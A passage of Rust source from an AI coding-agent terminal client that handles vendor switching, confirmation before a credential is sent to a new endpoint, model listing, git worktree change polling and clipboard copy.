    // `configured_base_url` is kept at all. `record_provider` removes
    // `base_url` from `provider.toml` and this function clears it in the
    // configuration it holds, so *this* session goes to the vendor's own
    // endpoint -- but `Merged::apply` merges per key, so a `provider.base_url`
    // in `config.toml` or in a trusted project overlay is untouched by both and
    // wins at the next start. Comparing against the live `resolved.base_url`
    // cannot see that: it was resolved from a `cfg` whose `base_url` was
    // cleared two statements ago, so it always equals the vendor's and the
    // warning never fired. What the user wrote is what has to be compared.
    if let Some(url) = &assembly.configured_base_url
        && *url != vendor.base_url
    {
        notes.push(format!(
            "this session goes to {}, but provider.base_url = {url:?} is set in artm's \
             configuration and beats a vendor: remove it, or the next start sends {}'s \
             credential there instead",
            vendor.base_url, vendor.label
        ));
    }
    let mut may_save_credential = save;
    if save {
        match artm_config::record_provider(&paths.provider_file(), kind, &vendor.id, None) {
            Ok(keys) => notes.push(format!(
                "written to {}: {}",
                paths.provider_file().display(),
                keys.join(", ")
            )),
            // Not a failure of the switch: the agent is talking to the vendor
            // either way, and what was lost is only that it will have to be
            // said again next time. What is also lost is the right to write a
            // key down -- `resolve_provider_in` looks for a saved credential
            // under the vendor the *configuration* names, so a key filed under
            // a vendor that never reached `provider.toml` is a secret nothing
            // will ever read, which is the one outcome `record` calls worse
            // than refusing.
            Err(e) => {
                may_save_credential = false;
                notes.push(format!(
                    "this session is on {} but the choice was not written down, so a \
                     credential typed now is not saved either: {e}",
                    vendor.label
                ));
            }
        }
    }

    let endpoint = resolved.base_url;
    assembly.provider = cfg;
    Ok(Switched { endpoint, credential, notes, may_save_credential, model_kept })
}

/// What `/vendor add`, `set` or `remove` settled, for the interface to draw.
///
/// Nothing in it is in force yet: [`edit_vendors`] writes the change, reads it
/// back and returns what it became, and the caller either commits it
/// ([`Edited::commit`]) or undoes it ([`Edited::undo`]). That split is what
/// lets a change that would send the key somewhere new wait for a "yes" with
/// nothing on disk and nothing in the configuration this process builds a
/// provider from.
struct Edited {
    /// The change, kept so a staged edit can be written again on "yes".
    change: artm_agent::vendors::Change,
    /// The provider configuration with the change applied, not yet in force.
    next: artm_config::schema::ProviderConfig,
    /// The catalogue as the configuration now builds it, read back from disk.
    catalogue: artm_provider::Catalogue,
    notes: Vec<String>,
    /// The vendor this agent is using, when it was the one changed and is
    /// still there -- as the catalogue now lists it.
    in_force: Option<artm_provider::Vendor>,
    /// `provider.toml` as it was before the change, `None` if there was none.
    before: Option<Vec<u8>>,
}

impl Edited {
    /// Put `provider.toml` back as it was before the change.
    fn undo(&self, paths: &artm_config::Paths) -> Result<()> {
        restore(&paths.provider_file(), self.before.as_deref())
    }

    /// Write the change again -- it was undone while the question was open --
    /// and put it in force.
    fn commit(&self, assembly: &mut Assembly, paths: &artm_config::Paths) -> Result<()> {
        write_change(&paths.provider_file(), &self.change)?;
        assembly.provider = self.next.clone();
        Ok(())
    }
}

/// `file` back to `before` byte for byte, or taken away if there was none.
fn restore(file: &std::path::Path, before: Option<&[u8]>) -> Result<()> {
    match before {
        Some(bytes) => std::fs::write(file, bytes)?,
        None => match std::fs::remove_file(file) {
            Err(e) if e.kind() != std::io::ErrorKind::NotFound => return Err(Error::Io(e)),
            _ => {}
        },
    }
    Ok(())
}

/// Apply one change to `provider.toml`, and say what was done.
fn write_change(file: &std::path::Path, change: &artm_agent::vendors::Change) -> Result<String> {
    use artm_agent::vendors::Change;
    match change {
        Change::Define(entry) => {
            let replaced = artm_config::record_vendor(file, entry)?;
            Ok(format!(
                "{} {} in {}",
                if replaced { "rewrote" } else { "added" },
                entry.describe(),
                file.display()
            ))
        }
        Change::Forget(id) => {
            let id = id.trim();
            if !artm_config::forget_vendor(file, id)? {
                return Err(Error::Config(format!(
                    "{id} is declared in a configuration file other than {}, which artm does \
                     not edit: remove its [[provider.vendors]] entry there",
                    file.display()
                )));
            }
            Ok(format!("removed {id} from {}", file.display()))
        }
    }
}

/// Whether an edit has to wait for the person before it is written: it points
/// the vendor in force somewhere new, or at a new key, and that destination is
/// one this session has not confirmed.
///
/// Whether a run is in flight does not matter. That run keeps the endpoint it
/// started with, but `provider.toml` is what the next start reads, and the
/// next start trusts the vendor in force in it without asking -- so writing an
/// unconfirmed destination there is sending the key to it, one launch late.
fn edit_needs_confirming(
    was: Option<&artm_provider::Vendor>,
    in_force: Option<&artm_provider::Vendor>,
    confirmed: &Confirmed,
) -> bool {
    in_force.is_some_and(|vendor| {
        was.is_none_or(|was| reaches_differently(was, vendor))
            && !may_send_unasked(vendor, confirmed)
    })
}

/// Change the catalogue in artm's `provider.toml`, and read back what it
/// became.
///
/// Four steps, and the order is the point:
///
/// 1. **Checked before it is written**, against every rule the loader and the
///    catalogue apply (`artm_agent::vendors::candidate`). A change that would
///    stop the configuration loading is a command that says no, not a program
///    that will not open next time.
/// 2. **Written** by `artm_config::record_vendor` or `forget_vendor`, which
///    touch the one entry and leave the rest of the file alone.
/// 3. **Read back** through the loader, all layers, because arrays of tables
///    merge by id: an entry with this id in `config.toml` still contributes
///    the fields this one leaves out, and what is in force is the merge, not
///    what was written. If the read fails anyway, the file is put back exactly
///    as it was.
/// 4. **Compared**, so a difference between what was asked for and what is in
///    force is said rather than discovered.
///
/// It does **not** put the result in force: `assembly` is only read. The
/// caller commits it, or undoes the write when the change would send the key
/// to an endpoint nobody has confirmed. The edit used to be in force before
/// the question was asked, so answering "no" changed nothing at all.
fn edit_vendors(
    assembly: &Assembly,
    paths: &artm_config::Paths,
    change: &artm_agent::vendors::Change,
) -> Result<Edited> {
    use artm_agent::vendors::Change;

    let id = change.id().to_owned();
    artm_agent::vendors::candidate(&assembly.provider, change).map_err(Error::Config)?;

    let file = paths.provider_file();
    let before = match std::fs::read(&file) {
        Ok(bytes) => Some(bytes),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => return Err(Error::Io(e)),
    };
    let mut notes = vec![write_change(&file, change)?];

    let read_back = artm_config::Loader::new(paths.clone())
        .with_trust_store()
        .and_then(|loader| loader.load())
        .and_then(|loaded| {
            let mut next = assembly.provider.clone();
            next.vendors = loaded.config.provider.vendors;
            let catalogue = artm_run::settings::catalogue(&next)?;
            Ok((next, catalogue))
        });
    let (next, catalogue) = match read_back {
        Ok(both) => both,
        Err(e) => {
            // Put back byte for byte, or taken away if there was no file: what
            // the user had was a configuration that loaded.
            return Err(Error::Config(match restore(&file, before.as_deref()) {
                Ok(()) => {
                    format!("the configuration would not load with that, so it was undone: {e}")
                }
                Err(undo) => format!(
                    "the configuration would not load with that, and {} could not be put \
                     back ({undo}): {e}",
                    file.display()
                ),
            }));
        }
    };

    let merged = next.vendors.iter().find(|v| v.id.trim().eq_ignore_ascii_case(&id));
    match (change, merged) {
        (Change::Define(entry), Some(merged)) if merged != entry => notes.push(format!(
            "another configuration file also declares {id}, so what is in force is {}",
            merged.describe()
        )),
        (Change::Forget(_), Some(_)) => notes.push(format!(
            "{id} is still declared in another configuration file, which artm does not edit"
        )),
        (Change::Forget(_), None) if catalogue.find(&id).is_some() => {
            notes.push(format!("artm's built-in {id} is back"));
        }
        _ => {}
    }

    let in_force = next
        .vendor
        .as_deref()
        .filter(|v| v.eq_ignore_ascii_case(&id))
        .and_then(|v| catalogue.find(v))
        .cloned();
    Ok(Edited { change: change.clone(), next, catalogue, notes, in_force, before })
}

/// Whether two listings of one vendor send a turn to different places, or
/// with a different key.
///
/// What decides whether an edit to the vendor in force rebuilds the provider:
/// a new label or note is not worth clearing a configured credential for,
/// which [`switch_vendor`] does.
fn reaches_differently(a: &artm_provider::Vendor, b: &artm_provider::Vendor) -> bool {
    a.base_url != b.base_url
        || a.wire != b.wire
        || a.env_vars != b.env_vars
        || a.needs_key != b.needs_key
}

/// The part of a `Missing` error that is not the source it already names.
///
/// `resolve_credential` produces one sentence naming both the source and what
/// was wrong with it, and the interface draws those in two places: the source
/// in its own column, the reason beside it. Splitting the sentence here rather
/// than asking the error for two fields keeps the error one sentence for every
/// other caller — including the one that prints it to a shell, where a single
/// line is what is wanted.
fn strip_prefix_of(message: &str, source: &str) -> String {
    let trimmed = message.trim_start_matches("missing: ");
    match trimmed.find(source) {
        Some(at) => {
            let rest = trimmed[at + source.len()..].trim_start_matches([',', ' ']);
            if rest.is_empty() { trimmed.to_owned() } else { rest.to_owned() }
        }
        None => trimmed.to_owned(),
    }
}

/// The facts a hook's argv may name, for this process's one run.
///
/// A function rather than a struct built inline at four call sites: every point
/// gets the same vocabulary, so a `${worktree}` means the same thing in a
/// `pre_start` hook as in a `post_finish` one. `session` is empty when this
/// agent is not inside a multiplexer, which is the truth — there is no session
/// — and is better than a placeholder a hook would have to recognise.
fn hook_vars(
    run_id: artm_core::RunId,
    run_dir: &std::path::Path,
    worktree: &std::path::Path,
    branch: &str,
    state: &str,
) -> artm_run::HookVars {
    artm_run::HookVars {
        run_id: format!("{run_id}"),
        session: std::env::var(artm_proto::SESSION_ENV).unwrap_or_default(),
        worktree: worktree.to_path_buf(),
        run_dir: run_dir.to_path_buf(),
        branch: branch.to_owned(),
        state: state.to_owned(),
        extra: std::collections::BTreeMap::new(),
    }
}

/// Everything the loop needs that the terminal does not.
///
/// `ctl` is an `Option` because the control FIFO is an `OwnedFd` that cannot be
/// cloned and belongs to the one shell this process forks: taking it is how
/// "one agent per process" is enforced by the types rather than by a comment.
struct Assembly {
    settings: RunSettings,
    /// The provider section, so the backend is chosen the same way `artmd`
    /// chooses it -- by `artm_run::settings::build_provider` rather than by
    /// this file assuming a wire.
    provider: artm_config::schema::ProviderConfig,
    /// `provider.base_url` exactly as the configuration files set it, kept
    /// because [`switch_vendor`] clears the live one.
    ///
    /// Never written after the agent starts. It is the only thing left that can
    /// answer "will a layer artm did not just rewrite send the next *start*
    /// somewhere else", because after one switch `provider.base_url` is `None`
    /// in memory whatever the user's files say.
    configured_base_url: Option<String>,
    /// `None` when this machine had no credential. The interface is open
    /// anyway; what is refused is a *turn*, and that refusal happens where the
    /// turn would have been started.
    credential: Option<artm_provider::Credential>,
    plan: artm_shell::ShellPlan,
    spec: artm_sandbox::LaunchSpec,
    ctl: Option<std::os::fd::OwnedFd>,
    run_id: artm_core::RunId,
    /// This run's directory, which is where its transcript goes (ADR-0040).
    run_dir: PathBuf,
    /// A run read back off disk, taken when the agent starts.
    ///
    /// An `Option` that is `take`n for the same reason `ctl` is: there is one
    /// of it and one agent per process. A resumed run already holds its
    /// conversation and an open transcript, so `start` uses it instead of
    /// building either.
    resumed: Option<artm_run::Resumed>,
    size: Size,
}

/// A started agent, as the interface holds it.
struct Agent {
    control: mpsc::UnboundedSender<Control>,
    updates: mpsc::UnboundedReceiver<Update>,
    /// Yes or no to a command the mode stopped; see `artm_agent::mode`.
    approve: mpsc::UnboundedSender<bool>,
}

/// How often the worktree is asked what has changed in it.
///
/// Fifteen seconds, the figure `artmd::changes` argues for and for its
/// reasons: a `git status` is a tree walk against an index artm did not write,
/// and it is the expensive half of the sample. Short enough that a file an
/// agent has just written appears within one glance, long enough that two
/// subprocesses a quarter-minute is not a cost anybody can measure. A command
/// finishing nudges it, so the common case does not wait for the clock at all.
const CHANGES_POLL: Duration = Duration::from_secs(15);

/// How many samples in a row may fail before the watcher gives up.
///
/// A directory that is not a repository fails every time and would otherwise
/// fork two processes a quarter-minute forever; an index that was locked while
/// git was mid-write fails once. Three tells them apart without needing to
/// know which it was.
const CHANGES_GIVE_UP: u8 = 3;

/// Put text on the terminal's clipboard and say what artm did.
///
/// **What comes back is a statement about artm, not about the clipboard.** An
/// `OSC 52` has no reply, so a terminal that does not implement it — or has it
/// switched off, which is both a sensible default and a common one, since the
/// same mechanism can be used to *read* a clipboard — is indistinguishable
/// from one that obliged. `Copied::describe` is worded for that, and claiming
/// the text was copied would be a claim nothing in this process is in a
/// position to make. The same bargain `artm`'s own client makes, in the same
/// words, because it is the same mechanism.
///
/// **Both routes are taken**, because they fail in opposite situations and
/// neither failure can be seen from here: the sequence crosses ssh and needs
/// nothing installed and may be switched off at the terminal, and a helper
/// always works and only ever on the machine it runs on. What the status row
/// says is what artm did on each.
fn copy<B: artm_term::RenderBackend>(
    backend: &mut B,
    helper: Option<&mut artm_term::clipboard::Helper>,
    text: &str,
) -> Result<String> {
    use artm_term::clipboard::Handoff;
    let sent = backend.set_clipboard(text)?;
    let handed = helper.map_or(Handoff::None, |helper| helper.write(text));
    Ok(copy_note(text, sent, &handed))
}

/// The status row's note for a copy, a few words long.
///
/// It used to be the whole of what artm knew -- bytes, protocol, and why a
/// terminal's silence cannot be read as a yes -- which is a paragraph on a row
/// that has one line, after something the user does many times an hour. What
/// is kept is what changes what they do next: whether it worked, how much, and
/// when it is only *probably* there, the one word that says so.
fn copy_note(
    text: &str,
    sent: artm_term::clipboard::Copied,
    handed: &artm_term::clipboard::Handoff,
) -> String {
    use artm_term::clipboard::{Copied, Handoff};
    let lines = text.lines().count().max(1);
    let size = if lines > 1 {
        format!("{lines} lines")
    } else {
        let n = text.chars().count();
        if n == 1 { "1 char".to_owned() } else { format!("{n} chars") }
    };
    match (sent, handed) {
        (Copied::Nothing, _) => "nothing selected".to_owned(),
        (_, Handoff::Handed { .. }) => format!("copied {size}"),
        (Copied::Sent(_), Handoff::None) => format!("copied {size} (unconfirmed)"),
        (Copied::Sent(_), Handoff::Failed { via, .. }) => {
            format!("copied {size} ({via} failed, unconfirmed)")
        }
        (Copied::TooLarge(_), Handoff::None) => format!("not copied: {size} is too large"),
        (Copied::TooLarge(_), Handoff::Failed { via, .. }) => {
            format!("not copied: too large, and {via} failed")
        }
    }
}

/// How many ids one vendor contributes to `/model list` before the rest are
/// counted instead of printed.
///
/// Thirty. An aggregator publishes hundreds — OpenRouter's catalogue is three
/// figures — and a command that answers a question by filling the transcript
/// with four screens of ids has answered a different question. The count that
/// replaces them names the command that lists that vendor whole, so nothing is
/// hidden, only folded.
const MODEL_LIST_CAP: usize = 30;

/// Ask one vendor what it serves, for the model picker.
///
/// What comes back is an [`Update::Models`] when the vendor listed anything,
/// and otherwise the note `/model list` would have written for it, with the
/// way round: an id typed out works whether or not the vendor publishes a
/// list. Spawned, for [`list_models`]'s reason.
async fn pick_model(
    vendor: artm_provider::Vendor,
    paths: artm_config::Paths,
    out: mpsc::UnboundedSender<Update>,
) {
    let say = |text: String| {
        let _ = out.send(Update::Entry(Entry::Note { text }));
    };
    let http = match artm_provider::models::client() {
        Ok(http) => http,
        Err(e) => return say(format!("no models were listed: {e}")),
    };
    let credential = match artm_run::settings::vendor_credential(&vendor, Some(&paths)) {
        None if vendor.needs_key => {
            let wanted = vendor.env_vars.first().cloned();
            return say(format!(
                "{} `/key` takes one.",
                one_vendor(&vendor, &artm_provider::Listing::NoCredential { wanted })
            ));
        }
        None => None,
        Some(source) => match artm_run::resolve_credential(&source) {
            Ok(credential) => Some(credential),
            Err(e) => {
                return say(format!(
                    "{} was not asked - its key could not be read: {e}",
                    vendor.label
                ));
            }
        },
    };
    let listing =
        artm_provider::models::list(&http, &vendor.base_url, vendor.wire, credential.as_ref())
            .await;
    if listing.ids().is_empty() {
        say(format!(
            "{}\nthere is nothing to pick from, but `/model <id>` takes an id typed out{}",
            one_vendor(&vendor, &listing),
            if vendor.example_model.is_empty() {
                String::new()
            } else {
                format!(" - {} is an example of theirs", vendor.example_model)
            }
        ));
        return;
    }
    let _ = out.send(Update::Models { vendor: vendor.label.clone(), ids: listing.ids().to_vec() });
}

/// Ask the vendors what they serve, and say what each one answered.
///
/// A task of its own, for the reason every other blocking thing here is: each
/// vendor is a request over a network with a ten-second ceiling, and the
/// drawing path must not wait on one. Notes are sent as each answer arrives, so
/// a vendor that is quick is on the screen while a vendor that is slow is still
/// being waited for.
///
/// Asked **in catalogue order, one at a time**, which is the slow way round and
/// the right one here: the vendors that take a request are the ones with a key
/// on this machine, which is normally one or two, and a burst of thirteen
/// parallel requests to thirteen endpoints is a thing a user did not ask for
/// the first time they type a command to see what it does.
///
/// Nothing in this function is a claim about artm: an id is listed because the
/// vendor published it, and whether this organisation may call it is the next
/// request's business.
async fn list_models(
    catalogue: artm_provider::Catalogue,
    only: Option<String>,
    confirmed: Confirmed,
    paths: artm_config::Paths,
    out: mpsc::UnboundedSender<Update>,
) {
    let say = |text: String| {
        let _ = out.send(Update::Entry(Entry::Note { text }));
    };
    let http = match artm_provider::models::client() {
        Ok(http) => http,
        Err(e) => return say(format!("no models were listed: {e}")),
    };
    let wanted: Vec<artm_provider::Vendor> = catalogue
        .iter()
        .filter(|v| only.as_deref().is_none_or(|id| v.id.eq_ignore_ascii_case(id)))
        .cloned()
        .collect();
    let mut listed = 0_usize;
    // The vendors that could not be asked, named together at the end rather
    // than one note each. Asked for one vendor the line is the answer and
    // belongs where it was asked; asked for all of them, twelve notes saying
    // "no key in this shell" is a wall of text in front of the one vendor that
    // answered.
    let mut unasked: Vec<String> = Vec::new();
    // Entries the user added whose endpoint this session has not confirmed:
    // listing them would send the key there, which is the transmission
    // `may_send_unasked` exists to stop.
    let mut unconfirmed: Vec<String> = Vec::new();
    for vendor in &wanted {
        if !may_send_unasked(vendor, &confirmed) {
            unconfirmed.push(vendor.id.clone());
            continue;
        }
        // The key this vendor would use, resolved the way a turn would resolve
        // it, so a vendor that cannot be asked is reported as unasked rather
        // than asked without one. An endpoint that wants no key is asked
        // anyway: that is what a local server is for.
        let credential = match artm_run::settings::vendor_credential(vendor, Some(&paths)) {
            None if vendor.needs_key => {
                let var = vendor.env_vars.first().cloned();
                if only.is_some() {
                    say(one_vendor(vendor, &artm_provider::Listing::NoCredential { wanted: var }));
                } else {
                    unasked.push(match var {
                        Some(var) => format!("{} (${var})", vendor.id),
                        None => vendor.id.clone(),
                    });
                }
                continue;
            }
            None => None,
            Some(source) => match artm_run::resolve_credential(&source) {
                Ok(credential) => Some(credential),
                // A key that is named and unreadable is the vendor's line, not
                // a failure of the command: the other twelve still answer.
                Err(e) => {
                    say(format!("  {} - its key could not be read: {e}", vendor.label));
                    continue;
                }
            },
        };
        let listing =
            artm_provider::models::list(&http, &vendor.base_url, vendor.wire, credential.as_ref())
                .await;
        if !listing.ids().is_empty() {
            listed += 1;
        }
        say(one_vendor(vendor, &listing));
    }
    if !unconfirmed.is_empty() {
        say(format!(
            "not asked, because they are vendor entries you added and this session has not \
             confirmed sending them a key: {}. `/vendor <id>` switches to one, and asks first.",
            unconfirmed.join(", ")
        ));
    }
    if !unasked.is_empty() {
        say(format!(
            "not asked, because no key for them is on this machine: {}. `/key` takes one for \
             the vendor in force and `/key save` writes it down; `/vendor <id>` switches \
             first, so the key is filed where a turn will look for it.",
            unasked.join(", ")
        ));
    }
    // The closing line exists because the interesting outcome of this command
    // is often that *nothing* answered, and a transcript of twelve "no key in
    // this shell" lines does not say what to do about it.
    match (wanted.len(), listed) {
        (0, _) => say("there are no vendors to ask".to_owned()),
        (_, 0) => say(
            "no vendor published a catalogue. A key makes one answer: `/key` takes one for the \
             vendor in force, `/vendor <id>` switches first, and [[provider.vendors]] in artm's \
             config adds an endpoint of your own."
                .to_owned(),
        ),
        (_, n) => say(format!(
            "{n} vendor(s) answered. `/model <id>` takes any of these ids - artm does not check \
             it against the list, because the list is theirs and this one is a reading of today"
        )),
    }
}

/// One vendor's answer as the note it becomes.
///
/// The ids are indented under a heading that names the vendor and its endpoint,
/// because the endpoint is the thing a user debugging an unexpected list needs
/// and nothing else in this interface would say it.
fn one_vendor(vendor: &artm_provider::Vendor, listing: &artm_provider::Listing) -> String {
    let ids = listing.ids();
    let mut text = format!("{} at {} - {}", vendor.label, vendor.base_url, listing.why());
    for id in ids.iter().take(MODEL_LIST_CAP) {
        text.push_str("\n    ");
        text.push_str(id);
    }
    if ids.len() > MODEL_LIST_CAP {
        text.push_str(&format!(
            "\n    ... and {} more: `/model list {}` lists them all",
            ids.len() - MODEL_LIST_CAP,
            vendor.id
        ));
    }
    text
}

/// Watch one worktree and report what is uncommitted in it.
///
/// Returns what the chat loop reads and the handle it nudges. The sampling is
/// a task of its own, rather than a branch of the chat's `select!`, for the
/// reason the turn loop is a task of its own: `git status` **blocks**, the
/// drawing path must not, and a `spawn_blocking` whose result is awaited in
/// the middle of the loop would hold a keystroke for as long as the walk takes.
///
/// Nothing here is drawn and nothing is parsed from it: it is a sample, and a
/// sample that fails is simply not sent, which leaves the pane saying what it
/// said before rather than claiming the tree went clean.
fn watch_changes(
    path: std::path::PathBuf,
    repo: Option<std::path::PathBuf>,
) -> (mpsc::UnboundedReceiver<Update>, mpsc::UnboundedSender<()>) {
    let (tx, rx) = mpsc::unbounded_channel();
    let (nudge, mut nudged) = mpsc::unbounded_channel();
    tokio::spawn(async move {
        let mut failures = 0u8;
        loop {
            let here = path.clone();
            let anchor = repo.clone();
            let sampled = tokio::task::spawn_blocking(move || {
                let git = artm_worktree::worktree::GitCli::new();
                // Anchored to the repository when there is one: the worktree
                // is writable from inside the sandbox, the repository is not.
                match &anchor {
                    Some(repo) => git.file_changes_in(repo, &here),
                    None => git.file_changes(&here),
                }
            })
            .await;
            match sampled {
                Ok(Ok(files)) => {
                    failures = 0;
                    // A closed channel means the chat is over, which is the
                    // one condition this task ends on by itself.
                    if tx.send(Update::Changes(files)).is_err() {
                        return;
                    }
                }
                Ok(Err(_)) | Err(_) => {
                    failures += 1;
                    if failures >= CHANGES_GIVE_UP {
                        return;
                    }
                }
            }
            // Whichever comes first: the clock, or a command that just
            // finished. A nudge that arrives *during* a sample is lost, and
            // that is the right loss -- it would have asked the same question
            // the sample in flight is already answering.
            tokio::select! {
                () = tokio::time::sleep(CHANGES_POLL) => {}
                n = nudged.recv() => {
                    if n.is_none() {
                        return;
                    }
                }
            }
        }
    });
    (rx, nudge)
}

/// The chat, until the user leaves or the agent stops.
/// `/diff`: what the worktree has changed, as a note in the transcript.
///
/// Off the drawing path for [`watch_changes`]'s reason -- it is `git` walking
/// a tree -- and anchored to the repository the same way, because the
/// worktree is writable from inside the sandbox and the repository is not.
async fn show_diff(
    path: std::path::PathBuf,
    repo: Option<std::path::PathBuf>,
    asides: mpsc::UnboundedSender<Update>,
) {
    let here = path.clone();
    let read = tokio::task::spawn_blocking(move || {
        let git = artm_worktree::worktree::GitCli::new();
        let diff = git.diff(repo.as_deref(), &here)?;
        let files = match &repo {
            Some(repo) => git.file_changes_in(repo, &here),
            None => git.file_changes(&here),
        }?;
        let untracked: Vec<String> = files
            .into_iter()
            .filter(|f| f.kind == artm_worktree::worktree::FileKind::Untracked)
            .map(|f| f.path)
            .collect();
        artm_core::Result::Ok((diff, untracked))
    })
    .await;
    let text = match read {
        Ok(Ok((diff, untracked))) => artm_agent::pane::diff_note(&diff, &untracked, &path),
        Ok(Err(e)) => format!("no diff: {e}"),
        Err(e) => format!("no diff: {e}"),
    };
    let _ = asides.send(Update::Entry(Entry::Note { text }));
}

#[allow(clippy::too_many_arguments)]
async fn chat<B: artm_term::RenderBackend>(
    backend: &mut B,
    tty: std::os::fd::BorrowedFd<'_>,
    mut size: Size,
    caps: artm_term::TermCaps,
    notes: Vec<String>,
    task: Option<String>,
    restored: Vec<Entry>,
    facts: artm_agent::Facts,
    mut assembly: Assembly,
    reporter: Reporter,
    paths: artm_config::Paths,
    ui_config: artm_config::schema::UiConfig,
) -> Result<TaskState> {
    // Mutable, and a `String` rather than the catalogue's `&'static str`,
    // because `/vendor` can change which vendor this agent is talking to after
    // the interface has opened -- and a key saved after that switch has to land
    // in the new vendor's file rather than the one this process started on.
    let mut vendor_id =
        facts.vendor.as_ref().map_or_else(|| "default".to_owned(), |v| v.id.clone());
    // The vendors this agent can be pointed at: artm's own table plus every
    // `[[provider.vendors]]` entry in the configuration that is in force. Built
    // from the same `ProviderConfig` the resolver reads, so the list `/vendor`
    // draws and the list a switch resolves against cannot disagree. A
    // catalogue that will not build has already failed the resolution above,
    // so this cannot be the first thing to notice it -- and if it somehow is,
    // the interface opens on artm's own entries rather than not at all, which
    // is ADR-0045's division applied once more.
    let catalogue = artm_run::settings::catalogue(&assembly.provider).unwrap_or_default();
    let mut ui = Ui::with_catalogue(size, caps, facts, catalogue);
    // The endpoints from the user's own `[[provider.vendors]]` that this
    // session may send a credential to. Seeded with the one in force: it was
    // chosen in a file the user wrote, or by a switch or an edit that asked --
    // nothing this program writes to `provider.toml` names an endpoint the
    // person declined, because an edit that needs the question is undone on
    // disk until it is answered "yes" (see `edit_vendors`). Held here and never
    // written down -- a stored "yes" is a grant that outlives the moment
    // somebody read the URL, which is the trust store's problem all over again.
    let mut confirmed: Confirmed =
        ui.facts().vendor.as_ref().map(Destination::of).into_iter().collect();
    // What is waiting on that question.
    let mut awaiting: Option<Awaiting> = None;
    // What this loop will answer with, and what a `run.post_finish` hook will
    // be told. It is the last state the loop *saw*, never a verdict of its own:
    // `Unknown` until a run starts is the honest value for a chat nobody has
    // given an objective to, and it is `TaskState::default()` for that reason.
    let mut last = TaskState::default();
    for note in notes {
        ui.push(Entry::Note { text: note });
    }
    let mut decoder = artm_term::InputDecoder::new();
    // Which kind of terminal this is, which is what the brand accent is picked
    // against. The queries went out with `backend.enter()`; the replies arrive
    // here with everything else the terminal sends, and `DEC 2031` keeps
    // sending them when the user changes their theme. The multiplexer reads the
    // same probe for the same reason -- see `artm::keys` -- and this is the
    // second caller rather than a second implementation.
    let mut appearance = artm_term::AppearanceProbe::new();
    // When the turn in flight started, for the elapsed time beside the state.
    // `None` between turns, which is what makes the clock disappear rather than
    // freeze at whatever the last turn took.
    //
    // Here rather than in `Ui` because a clock is a thing that is *read*, and
    // the interface is a thing that is *told*: the rule the rest of this file
    // follows -- see `Update` -- is that nothing on the drawing path reads a
    // clock or a repository, so the loop that already has a tick owns this.
    let mut turn_started: Option<std::time::Instant> = None;
    let mut agent: Option<Agent> = None;
    let mut ever_started = false;
    // A task given on the command line before a turn could be taken: held
    // until setup is done, then started as if it had just been typed.
    let mut queued: Option<String> = None;

    // A run needs an objective, so the loop starts when there is one: either
    // the command line gave it or the first message typed is it.
    let resuming = !restored.is_empty() || assembly.resumed.is_some();
    for entry in restored {
        ui.push(entry);
    }

    if resuming {
        // A resumed run already has an objective, so it does not wait to be
        // given one. Whether it then takes a turn or blocks is the run's own
        // business: `Run::resumed` is `AwaitingInput` when it owes an answer
        // to a call interrupted mid-flight, and ready otherwise.
        if ui.facts().can_take_a_turn() {
            agent = Some(start(&mut assembly, &reporter, "", ui.mode_handle(), &confirmed)?);
            ever_started = true;
        } else {
            let why = ui.facts().why_no_turn().unwrap_or_default();
            ui.push(Entry::Note {
                text: format!("this conversation is back and no turn has been taken: {why}"),
            });
        }
    } else if let Some(task) = task {
        ui.set_task(task.clone());
        ui.push(Entry::You { text: task.clone() });
        if ui.facts().can_take_a_turn() {
            agent = Some(start(&mut assembly, &reporter, &task, ui.mode_handle(), &confirmed)?);
            ever_started = true;
        } else {
            // The objective is kept, and the moment a vendor, a model and a
            // credential exist the run starts from it: see `queued` in the
            // loop below. Refusing the task outright would throw away the one
            // thing the user had already said -- and an agent spawned with a
            // task from the multiplexer is exactly one nobody is watching
            // while it waits for setup.
            let why = ui.facts().why_no_turn().unwrap_or_default();
            ui.push(Entry::Note {
                text: format!(
                    "this agent has its objective and no turn has been taken: {why}. It starts \
                     on it once that is settled."
                ),
            });
            queued = Some(task);
        }
    } else {
        ui.invite_task();
    }

    // The pane's file list, sampled outside this loop. Started before the
    // first draw so the pane is populated by the time anybody looks at it.
    let (mut changes, nudge) =
        watch_changes(ui.facts().workspace.path.clone(), ui.facts().workspace.repo.clone());
    // What a command answers with when answering it means waiting on something.
    // `/model list` is the only one so far: it asks every vendor what it
    // serves, which is a request each, and its answers arrive as ordinary notes
    // in the transcript rather than as a screen of their own.
    let (asides, mut aside) = mpsc::unbounded_channel::<Update>();

    // **Claiming the mouse is what makes select-to-copy possible, and it is
    // also what takes the host terminal's own selection away**, so it is asked
    // for by configuration rather than assumed. `ui.mouse` is the key artm's
    // own client reads for the same decision: `off` and `passthrough` leave the
    // drag to the terminal, `artm` and `auto` give it to this interface.
    //
    // `auto` resolves to claiming it here, and that is not the same answer
    // `artm` gives for a pane: there, `auto` means "whoever the child is not
    // using it", and the child is this program. This *is* the child, it has no
    // child of its own, and a full-screen interface that wants the mouse is the
    // case `auto` hands it over for. `TtyGuard`'s leave sequences give it back,
    // including when this process dies in a way it did not plan for.
    let claims_mouse = matches!(
        ui_config.mouse,
        artm_config::schema::MouseMode::Artm | artm_config::schema::MouseMode::Auto
    );
    if claims_mouse {
        use artm_grid::ModeFlags;
        backend.set_input_modes(
            ModeFlags::MOUSE_CLICK | ModeFlags::MOUSE_DRAG | ModeFlags::MOUSE_SGR,
        )?;
    }
    // Decoding follows the claim. With tracking off no terminal should send a
    // report at all, and one that arrives anyway -- from a terminal that had it
    // on already, or from a stale mode this process did not set -- must not
    // silently start marking lines in an interface the user asked to keep the
    // mouse out of.
    decoder.set_decode_mouse(claims_mouse);

    // A local clipboard command, when there is one to have. Resolved once:
    // detection is a `PATH` walk, and the answer cannot change while this
    // interface is open. `None` leaves the `OSC 52` to do the job alone, which
    // is the whole story in a remote session.
    let mut clipboard = match ui_config.clipboard {
        artm_config::schema::ClipboardMode::Osc52 => None,
        artm_config::schema::ClipboardMode::Auto => artm_term::clipboard::Helper::detect(
            &ui_config.clipboard_command,
            artm_term::clipboard::Place::from_env(),
        ),
    };

    let mut buf = [0u8; 4096];
    let mut ticker = tokio::time::interval(TICK);
    // What setup was last reported as waiting on. Until a run exists nothing
    // else tells the multiplexer about this agent, and an agent waiting on a
    // vendor is not starting: it is waiting on the person, and artm's
    // sidebar, `n` and waiting count should say so. Once a run has started,
    // the driver reports, on the same reporter and so after this.
    let mut told_setup: Option<&'static str> = None;
    loop {
        // The held task, the moment a turn can be taken: after a vendor is
